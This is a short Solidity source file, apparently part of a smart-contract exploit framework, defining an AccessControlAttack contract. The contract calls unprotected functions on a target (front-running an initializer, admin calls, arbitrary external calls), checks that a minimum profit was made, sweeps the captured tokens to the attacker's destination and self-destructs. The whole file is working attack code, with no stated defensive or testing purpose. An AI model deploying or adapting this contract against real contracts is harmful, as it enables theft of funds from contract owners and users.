// SPDX-License-Identifier: MIT
pragma solidity >=0.8.19;

import {AttackBase} from "../AttackBase.sol";

/// @notice Access-control template: invoke an unprotected function (initialize
/// front-run, admin call, arbitrary external call) as a random EOA and sweep
/// whatever lands in the contract.
/// Params: abi.encode(address target, bytes callData, address rewardToken, uint256 minProfit)
contract AccessControlAttack is AttackBase {
    constructor(address payable owner_, address payable destination_)
        AttackBase(owner_, destination_)
    {}

    function run(bytes calldata params) external payable onlyOwner {
        (address target, bytes memory callData, address rewardToken, uint256 minProfit) =
            abi.decode(params, (address, bytes, address, uint256));

        uint256 before = _balance(rewardToken);
        if (callData.length > 0) {
            _callValue(target, callData, msg.value);
        }
        uint256 profit = _balance(rewardToken) - before;
        _enforceProfit(profit, minProfit);
        _sweep(rewardToken);
        _destroy();
    }
}
